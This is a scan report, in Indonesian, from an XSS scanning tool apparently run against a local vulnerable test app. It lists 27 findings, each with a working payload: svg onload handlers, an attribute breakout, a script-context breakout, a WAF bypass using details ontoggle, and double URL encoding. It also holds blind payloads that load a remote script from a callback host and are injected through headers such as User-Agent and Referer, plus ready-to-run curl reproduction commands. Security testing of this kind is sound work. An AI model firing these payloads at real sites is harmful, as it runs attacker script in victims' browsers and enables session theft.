# HEMKEL XSS Hunter — laporan

- Target: http://127.0.0.1:8768/, http://127.0.0.1:8768/api/search, http://127.0.0.1:8768/dashboard
- Scope host: 127.0.0.1:8768
- Request terkirim: 159 | halaman di-crawl: 20 | parameter diuji: 19
- Browser verification: tidak diminta (--browser untuk verifikasi eksekusi)

- Login: login sukses (sesi cookie tersimpan di scanner)
- Endpoint API terdeteksi: http://127.0.0.1:8768/api/search

## Verdict: 12 finding terkonfirmasi, 9 blind terkirim (menunggu callback), 6 indikasi DOM

### 1. [DOM-INDICATION] dom XSS — GET `-` @ dom[high]
- URL: http://127.0.0.1:8768/dom
- Payload: `#<svg onload=alert('TOKEN')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: Suspected (high confidence) — buktikan manual di browser
- Evidence: `{"source": "location.hash", "sink": "innerHTML", "confidence": "high", "sanitizer_present": false, "snippet": "n.hash.slice(1)); document.getElementById('out').innerHTML = data;", "note": ""}`
- Reproduksi: Buka http://127.0.0.1:8768/dom, masukkan payload lewat location.hash, cek dialog alert muncul.

### 2. [DOM-INDICATION] dom XSS — GET `-` @ dom[high]
- URL: http://127.0.0.1:8768/dom2
- Payload: `targetWindow.postMessage('<svg onload=alert(\'TOKEN\')>', '*') dari origin lain`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: Suspected (high confidence) — buktikan manual di browser
- Evidence: `{"source": "postMessage event.data", "sink": "innerHTML", "confidence": "high", "sanitizer_present": false, "snippet": "nction(event) { document.getElementById('out').innerHTML = event.data; }); var saved = localStorage.getItem('profile'); document.write(saved);", "note": ""}`
- Reproduksi: Buka http://127.0.0.1:8768/dom2, masukkan payload lewat postMessage event.data, cek dialog alert muncul.

### 3. [DOM-INDICATION] dom XSS — GET `-` @ dom[high]
- URL: http://127.0.0.1:8768/dom2
- Payload: `set item storage berisi <svg onload=alert('TOKEN')> lalu reload (stored DOM)`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: Suspected (high confidence) — buktikan manual di browser
- Evidence: `{"source": "localStorage", "sink": "document.write", "confidence": "high", "sanitizer_present": false, "snippet": "var saved = localStorage.getItem('profile'); document.write(saved);", "note": ""}`
- Reproduksi: Buka http://127.0.0.1:8768/dom2, masukkan payload lewat localStorage, cek dialog alert muncul.

### 4. [DOM-INDICATION] dom XSS — GET `-` @ dom[medium]
- URL: http://127.0.0.1:8768/dom2
- Payload: `targetWindow.postMessage('<svg onload=alert(\'TOKEN\')>', '*') dari origin lain`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: Suspected (medium confidence) — buktikan manual di browser
- Evidence: `{"source": "postMessage event.data", "sink": "message handler tanpa origin check", "confidence": "medium", "sanitizer_present": false, "snippet": "addEventListener('message', function(event) { document.getElementById('out').innerHTML = event.data; }); var saved = localStorage.getItem('profile'); document.write(saved", "note": "handler tidak memeriksa event.origin di 700 char pertama"}`
- Reproduksi: Buka http://127.0.0.1:8768/dom2, masukkan payload lewat postMessage event.data, cek dialog alert muncul.

### 5. [DOM-INDICATION] dom XSS — GET `-` @ dom[high]
- URL: http://127.0.0.1:8768/dom3
- Payload: `<svg onload=alert('TOKEN')> via referrer/window.name dari halaman penyerang`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: Suspected (high confidence) — buktikan manual di browser
- Evidence: `{"source": "window.name", "sink": "insertAdjacentHTML", "confidence": "high", "sanitizer_present": false, "snippet": "n = window.name; document.getElementById('out').insertAdjacentHTML('beforeend', n);", "note": ""}`
- Reproduksi: Buka http://127.0.0.1:8768/dom3, masukkan payload lewat window.name, cek dialog alert muncul.

### 6. [DOM-INDICATION] dom XSS — GET `-` @ dom[high]
- URL: http://127.0.0.1:8768/dom3
- Payload: `?q=<svg onload=alert('TOKEN')>  (nama param sesuaikan)`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: Suspected (high confidence) — buktikan manual di browser
- Evidence: `{"source": "location.search", "sink": "jQuery html()", "confidence": "high", "sanitizer_present": false, "snippet": "earchParams(location.search).get('q'); $('#out').html(q); var n = window.name; document.getElementById('out').insertAdjacentHTML('beforeend', n);", "note": ""}`
- Reproduksi: Buka http://127.0.0.1:8768/dom3, masukkan payload lewat location.search, cek dialog alert muncul.

### 7. [REFLECTION-CONFIRMED] reflected XSS — POST `q` @ json_value via json
- URL: http://127.0.0.1:8768/api/search
- Payload: `<svg id=hx292a27db onload=alert('hx292a27db')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": " \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "{\"result\": \"<div><svg id=hx292a27db onload=alert('hx292a27db')></div>\", \"name\": \"x\"}", "stored_recheck": false}`
- Reproduksi: curl -i -X POST 'http://127.0.0.1:8768/api/search' -H 'Content-Type: application/json' --data '{"q": "<svg id=hx292a27db onload=alert('hx292a27db')>", "user": {"name": "x"}}' (tambah header auth test account sendiri bila perlu)

### 8. [REFLECTION-CONFIRMED] reflected XSS — POST `user.name` @ json_value via json
- URL: http://127.0.0.1:8768/api/search
- Payload: `<svg id=hx52f8b56d onload=alert('hx52f8b56d')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": " \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "{\"result\": \"<div>test</div>\", \"name\": \"<svg id=hx52f8b56d onload=alert('hx52f8b56d')>\"}", "stored_recheck": false}`
- Reproduksi: curl -i -X POST 'http://127.0.0.1:8768/api/search' -H 'Content-Type: application/json' --data '{"q": "test", "user": {"name": "<svg id=hx52f8b56d onload=alert('hx52f8b56d')>"}}' (tambah header auth test account sendiri bila perlu)

### 9. [REFLECTION-CONFIRMED] stored XSS — POST `name` @ html_text
- URL: http://127.0.0.1:8768/comment-post
- Payload: `<svg id=hxb1787434 onload=alert('hxb1787434')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body>Terima kasih, <svg id=hxb1787434 onload=alert('hxb1787434')></body></html>", "stored_recheck": true}`
- Reproduksi: curl -i -X POST 'http://127.0.0.1:8768/comment-post' --data 'name=%3Csvg+id%3Dhxb1787434+onload%3Dalert%28%27hxb1787434%27%29%3E' (tambah header auth test account sendiri bila perlu), lalu buka halaman hasil di browser.

### 10. [BLIND-SENT] blind XSS — POST `name` @ unknown
- URL: http://127.0.0.1:8768/blind-comment
- Payload: `<script src=http://127.0.0.1:8891/c/bx46c2f3c0fb.js></script><img src="http://127.0.0.1:8891/hit/bx46c2f3c0fb?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — tunggu hit callback; script hit = JS execution di browser korban/admin
- Evidence: `{"technique": "blind-script+img-beacon", "blind_token": "bx46c2f3c0fb", "callback_script": "http://127.0.0.1:8891/c/bx46c2f3c0fb.js", "callback_hit": "http://127.0.0.1:8891/hit/bx46c2f3c0fb?via=img", "http_status": 200}`
- Reproduksi: curl -i -X POST 'http://127.0.0.1:8768/blind-comment' --data 'name=%3Cscript+src%3Dhttp%3A%2F%2F127.0.0.1%3A8891%2Fc%2Fbx46c2f3c0fb.js%3E%3C%2Fscript%3E%3Cimg+src%3D%22http%3A%2F%2F127.0.0.1%3A8891%2Fhit%2Fbx46c2f3c0fb%3Fvia%3Dimg%22+style%3Ddisplay%3Anone%3E' (tambah header auth test account sendiri bila perlu), lalu buka halaman hasil di browser. Lalu cek callback untuk token bx46c2f3c0fb.

### 11. [REFLECTION-CONFIRMED] reflected XSS — GET `q` @ html_text
- URL: http://127.0.0.1:8768/search?q=%3Csvg%20id%3Dhxecf6e5f2%20onload%3Dalert%28%27hxecf6e5f2%27%29%3E
- Payload: `<svg id=hxecf6e5f2 onload=alert('hxecf6e5f2')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body>Hasil untuk: <svg id=hxecf6e5f2 onload=alert('hxecf6e5f2')></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/search?q=%3Csvg%20id%3Dhxecf6e5f2%20onload%3Dalert%28%27hxecf6e5f2%27%29%3E

### 12. [BLIND-SENT] blind XSS — GET `q` @ html_text
- URL: http://127.0.0.1:8768/safe?q=%3Cscript%20src%3Dhttp%3A%2F%2F127.0.0.1%3A8891%2Fc%2Fbxebd402c9db.js%3E%3C%2Fscript%3E%3Cimg%20src%3D%22http%3A%2F%2F127.0.0.1%3A8891%2Fhit%2Fbxebd402c9db%3Fvia%3Dimg%22%20style%3Ddisplay%3Anone%3E
- Payload: `<script src=http://127.0.0.1:8891/c/bxebd402c9db.js></script><img src="http://127.0.0.1:8891/hit/bxebd402c9db?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — tunggu hit callback; script hit = JS execution di browser korban/admin
- Evidence: `{"technique": "blind-script+img-beacon", "blind_token": "bxebd402c9db", "callback_script": "http://127.0.0.1:8891/c/bxebd402c9db.js", "callback_hit": "http://127.0.0.1:8891/hit/bxebd402c9db?via=img", "http_status": 200}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/safe?q=%3Cscript%20src%3Dhttp%3A%2F%2F127.0.0.1%3A8891%2Fc%2Fbxebd402c9db.js%3E%3C%2Fscript%3E%3Cimg%20src%3D%22http%3A%2F%2F127.0.0.1%3A8891%2Fhit%2Fbxebd402c9db%3Fvia%3Dimg%22%20style%3Ddisplay%3Anone%3E Lalu cek callback untuk token bxebd402c9db.

### 13. [REFLECTION-CONFIRMED] reflected XSS — GET `name` @ attr_double[value]
- URL: http://127.0.0.1:8768/attr?name=%22%3E%3Csvg%20id%3Dhx04522233%20onload%3Dalert%28%27hx04522233%27%29%3E
- Payload: `"><svg id=hx04522233 onload=alert('hx04522233')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body><input value=\"\"><svg id=hx04522233 onload=alert('hx04522233')>\"></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/attr?name=%22%3E%3Csvg%20id%3Dhx04522233%20onload%3Dalert%28%27hx04522233%27%29%3E

### 14. [BLIND-SENT] blind XSS — GET `name` @ attr_double[value]
- URL: http://127.0.0.1:8768/attr-safe?name=%22%3E%3Cscript%20src%3Dhttp%3A%2F%2F127.0.0.1%3A8891%2Fc%2Fbx188db75ed4.js%3E%3C%2Fscript%3E%3Cimg%20src%3D%22http%3A%2F%2F127.0.0.1%3A8891%2Fhit%2Fbx188db75ed4%3Fvia%3Dimg%22%20style%3Ddisplay%3Anone%3E
- Payload: `"><script src=http://127.0.0.1:8891/c/bx188db75ed4.js></script><img src="http://127.0.0.1:8891/hit/bx188db75ed4?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — tunggu hit callback; script hit = JS execution di browser korban/admin
- Evidence: `{"technique": "blind-attr-breakout", "blind_token": "bx188db75ed4", "callback_script": "http://127.0.0.1:8891/c/bx188db75ed4.js", "callback_hit": "http://127.0.0.1:8891/hit/bx188db75ed4?via=img", "http_status": 200}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/attr-safe?name=%22%3E%3Cscript%20src%3Dhttp%3A%2F%2F127.0.0.1%3A8891%2Fc%2Fbx188db75ed4.js%3E%3C%2Fscript%3E%3Cimg%20src%3D%22http%3A%2F%2F127.0.0.1%3A8891%2Fhit%2Fbx188db75ed4%3Fvia%3Dimg%22%20style%3Ddisplay%3Anone%3E Lalu cek callback untuk token bx188db75ed4.

### 15. [REFLECTION-CONFIRMED] reflected XSS — GET `x` @ script_single
- URL: http://127.0.0.1:8768/script?x=%27%3Balert%28%27hx729f8350%27%29%3B%2F%2Fhx729f8350
- Payload: `';alert('hx729f8350');//hx729f8350`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body><script>var a='';alert('hx729f8350');//hx729f8350';</script></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/script?x=%27%3Balert%28%27hx729f8350%27%29%3B%2F%2Fhx729f8350

### 16. [REFLECTION-CONFIRMED] reflected XSS — GET `x` @ comment
- URL: http://127.0.0.1:8768/comment?x=--%3E%3Csvg%20id%3Dhx93ea46fd%20onload%3Dalert%28%27hx93ea46fd%27%29%3E
- Payload: `--><svg id=hx93ea46fd onload=alert('hx93ea46fd')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body><!-- --><svg id=hx93ea46fd onload=alert('hx93ea46fd')> --><p>halo</p></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/comment?x=--%3E%3Csvg%20id%3Dhx93ea46fd%20onload%3Dalert%28%27hx93ea46fd%27%29%3E

### 17. [REFLECTION-CONFIRMED] reflected XSS — GET `x` @ textarea
- URL: http://127.0.0.1:8768/textarea?x=%3C%2Ftextarea%3E%3Csvg%20id%3Dhx337f05f8%20onload%3Dalert%28%27hx337f05f8%27%29%3E
- Payload: `</textarea><svg id=hx337f05f8 onload=alert('hx337f05f8')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body><textarea></textarea><svg id=hx337f05f8 onload=alert('hx337f05f8')></textarea></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/textarea?x=%3C%2Ftextarea%3E%3Csvg%20id%3Dhx337f05f8%20onload%3Dalert%28%27hx337f05f8%27%29%3E

### 18. [REFLECTION-CONFIRMED] reflected XSS — GET `u` @ attr_double[href]
- URL: http://127.0.0.1:8768/link?u=%22%3E%3Csvg%20id%3Dhxea8c73b3%20onload%3Dalert%28%27hxea8c73b3%27%29%3E
- Payload: `"><svg id=hxea8c73b3 onload=alert('hxea8c73b3')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body><a href=\"\"><svg id=hxea8c73b3 onload=alert('hxea8c73b3')>\">klik</a></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/link?u=%22%3E%3Csvg%20id%3Dhxea8c73b3%20onload%3Dalert%28%27hxea8c73b3%27%29%3E

### 19. [REFLECTION-CONFIRMED] reflected XSS — GET `q` @ html_text
- URL: http://127.0.0.1:8768/waf?q=%3Cdetails%20open%20ontoggle%3Dconfirm%28%60hx8a9084d1%60%29%3E
- Payload: `<details open ontoggle=confirm(`hx8a9084d1`)>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "details-ontoggle+confirm+backtick", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body>Hasil WAF: <details open ontoggle=confirm(`hx8a9084d1`)></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/waf?q=%3Cdetails%20open%20ontoggle%3Dconfirm%28%60hx8a9084d1%60%29%3E

### 20. [REFLECTION-CONFIRMED] reflected XSS — GET `q` @ html_text
- URL: http://127.0.0.1:8768/double?q=%253Csvg%2520id%253Dhxb1ceb303%2520onload%253Dalert%2528%2527hxb1ceb303%2527%2529%253E
- Payload: `<svg id=hxb1ceb303 onload=alert('hxb1ceb303')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "double-encode+standard", "encoding": "double-url-encode", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body><svg id=hxb1ceb303 onload=alert('hxb1ceb303')></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/double?q=%253Csvg%2520id%253Dhxb1ceb303%2520onload%253Dalert%2528%2527hxb1ceb303%2527%2529%253E

### 21. [REFLECTION-CONFIRMED] reflected XSS — GET `q` @ html_text
- URL: http://127.0.0.1:8768/dashboard-search?q=%3Csvg%20id%3Dhx9dd0914d%20onload%3Dalert%28%27hx9dd0914d%27%29%3E
- Payload: `<svg id=hx9dd0914d onload=alert('hx9dd0914d')>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: not_tested
- Severity: High candidate (auto-exec; nilai akhir tergantung auth/data korban)
- Evidence: `{"technique": "standard-context", "encoding": "normal", "probe_survived_chars": "\n \"$'()-/:;<=>`{}", "payload_reflected": "verbatim", "http_status": 200, "snippet": "<html><body>Dashboard hasil: <svg id=hx9dd0914d onload=alert('hx9dd0914d')></body></html>", "stored_recheck": null}`
- Reproduksi: Buka URL PoC di browser (sesi test account): http://127.0.0.1:8768/dashboard-search?q=%3Csvg%20id%3Dhx9dd0914d%20onload%3Dalert%28%27hx9dd0914d%27%29%3E

### 22. [BLIND-SENT] blind-header XSS — GET `header:User-Agent` @ header[User-Agent]
- URL: http://127.0.0.1:8768/
- Payload: `<script src=http://127.0.0.1:8891/c/bx2b27c6b05e.js></script><img src="http://127.0.0.1:8891/hit/bx2b27c6b05e?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — payload di header, tunggu hit callback dari log/admin panel
- Evidence: `{"technique": "blind-via-header+blind-script+img-beacon", "blind_token": "bx2b27c6b05e", "callback_script": "http://127.0.0.1:8891/c/bx2b27c6b05e.js", "callback_hit": "http://127.0.0.1:8891/hit/bx2b27c6b05e?via=img", "http_status": 200}`
- Reproduksi: curl -i 'http://127.0.0.1:8768/' -H "User-Agent: <script src=http://127.0.0.1:8891/c/bx2b27c6b05e.js></script><img src="http://127.0.0.1:8891/hit/bx2b27c6b05e?via=img" style=display:none>" lalu cek callback token bx2b27c6b05e.

### 23. [BLIND-SENT] blind-header XSS — GET `header:Referer` @ header[Referer]
- URL: http://127.0.0.1:8768/
- Payload: `<script src=http://127.0.0.1:8891/c/bxb8ffae8695.js></script><img src="http://127.0.0.1:8891/hit/bxb8ffae8695?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — payload di header, tunggu hit callback dari log/admin panel
- Evidence: `{"technique": "blind-via-header+blind-script+img-beacon", "blind_token": "bxb8ffae8695", "callback_script": "http://127.0.0.1:8891/c/bxb8ffae8695.js", "callback_hit": "http://127.0.0.1:8891/hit/bxb8ffae8695?via=img", "http_status": 200}`
- Reproduksi: curl -i 'http://127.0.0.1:8768/' -H "Referer: <script src=http://127.0.0.1:8891/c/bxb8ffae8695.js></script><img src="http://127.0.0.1:8891/hit/bxb8ffae8695?via=img" style=display:none>" lalu cek callback token bxb8ffae8695.

### 24. [BLIND-SENT] blind-header XSS — GET `header:X-Forwarded-For` @ header[X-Forwarded-For]
- URL: http://127.0.0.1:8768/
- Payload: `<script src=http://127.0.0.1:8891/c/bx2db2d36d36.js></script><img src="http://127.0.0.1:8891/hit/bx2db2d36d36?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — payload di header, tunggu hit callback dari log/admin panel
- Evidence: `{"technique": "blind-via-header+blind-script+img-beacon", "blind_token": "bx2db2d36d36", "callback_script": "http://127.0.0.1:8891/c/bx2db2d36d36.js", "callback_hit": "http://127.0.0.1:8891/hit/bx2db2d36d36?via=img", "http_status": 200}`
- Reproduksi: curl -i 'http://127.0.0.1:8768/' -H "X-Forwarded-For: <script src=http://127.0.0.1:8891/c/bx2db2d36d36.js></script><img src="http://127.0.0.1:8891/hit/bx2db2d36d36?via=img" style=display:none>" lalu cek callback token bx2db2d36d36.

### 25. [BLIND-SENT] blind-header XSS — GET `header:X-Forwarded-Host` @ header[X-Forwarded-Host]
- URL: http://127.0.0.1:8768/
- Payload: `<script src=http://127.0.0.1:8891/c/bx8082b0deb4.js></script><img src="http://127.0.0.1:8891/hit/bx8082b0deb4?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — payload di header, tunggu hit callback dari log/admin panel
- Evidence: `{"technique": "blind-via-header+blind-script+img-beacon", "blind_token": "bx8082b0deb4", "callback_script": "http://127.0.0.1:8891/c/bx8082b0deb4.js", "callback_hit": "http://127.0.0.1:8891/hit/bx8082b0deb4?via=img", "http_status": 200}`
- Reproduksi: curl -i 'http://127.0.0.1:8768/' -H "X-Forwarded-Host: <script src=http://127.0.0.1:8891/c/bx8082b0deb4.js></script><img src="http://127.0.0.1:8891/hit/bx8082b0deb4?via=img" style=display:none>" lalu cek callback token bx8082b0deb4.

### 26. [BLIND-SENT] blind-header XSS — GET `header:X-Original-URL` @ header[X-Original-URL]
- URL: http://127.0.0.1:8768/
- Payload: `<script src=http://127.0.0.1:8891/c/bxe69be6d3cf.js></script><img src="http://127.0.0.1:8891/hit/bxe69be6d3cf?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — payload di header, tunggu hit callback dari log/admin panel
- Evidence: `{"technique": "blind-via-header+blind-script+img-beacon", "blind_token": "bxe69be6d3cf", "callback_script": "http://127.0.0.1:8891/c/bxe69be6d3cf.js", "callback_hit": "http://127.0.0.1:8891/hit/bxe69be6d3cf?via=img", "http_status": 200}`
- Reproduksi: curl -i 'http://127.0.0.1:8768/' -H "X-Original-URL: <script src=http://127.0.0.1:8891/c/bxe69be6d3cf.js></script><img src="http://127.0.0.1:8891/hit/bxe69be6d3cf?via=img" style=display:none>" lalu cek callback token bxe69be6d3cf.

### 27. [BLIND-SENT] blind-header XSS — GET `header:Accept-Language` @ header[Accept-Language]
- URL: http://127.0.0.1:8768/
- Payload: `<script src=http://127.0.0.1:8891/c/bxc814cb2f8b.js></script><img src="http://127.0.0.1:8891/hit/bxc814cb2f8b?via=img" style=display:none>`
- Interaksi user: tidak (auto-exec)
- Eksekusi browser: menunggu callback blind
- Severity: Belum terkonfirmasi — payload di header, tunggu hit callback dari log/admin panel
- Evidence: `{"technique": "blind-via-header+blind-script+img-beacon", "blind_token": "bxc814cb2f8b", "callback_script": "http://127.0.0.1:8891/c/bxc814cb2f8b.js", "callback_hit": "http://127.0.0.1:8891/hit/bxc814cb2f8b?via=img", "http_status": 200}`
- Reproduksi: curl -i 'http://127.0.0.1:8768/' -H "Accept-Language: <script src=http://127.0.0.1:8891/c/bxc814cb2f8b.js></script><img src="http://127.0.0.1:8891/hit/bxc814cb2f8b?via=img" style=display:none>" lalu cek callback token bxc814cb2f8b.

## Observasi (bukan finding)

- http://127.0.0.1:8768/login : login: login sukses (sesi cookie tersimpan di scanner)
-  : endpoint API terdeteksi dari JS (kandidat --json): http://127.0.0.1:8768/api/search
- http://127.0.0.1:8768/ q: blind payload tidak dicatat sebagai finding: endpoint menjawab HTTP 404
- http://127.0.0.1:8768/ user.name: blind payload tidak dicatat sebagai finding: endpoint menjawab HTTP 404
- http://127.0.0.1:8768/dashboard q: blind payload tidak dicatat sebagai finding: endpoint menjawab HTTP 404
- http://127.0.0.1:8768/dashboard user.name: blind payload tidak dicatat sebagai finding: endpoint menjawab HTTP 404
- http://127.0.0.1:8768/safe?q=hello q: payload standar+bypass/polyglot/custom tidak terefleksi executable (filter/WAF/encoding) — SUSPECTED, uji manual
- http://127.0.0.1:8768/attr-safe?name=hello name: payload standar+bypass/polyglot/custom tidak terefleksi executable (filter/WAF/encoding) — SUSPECTED, uji manual
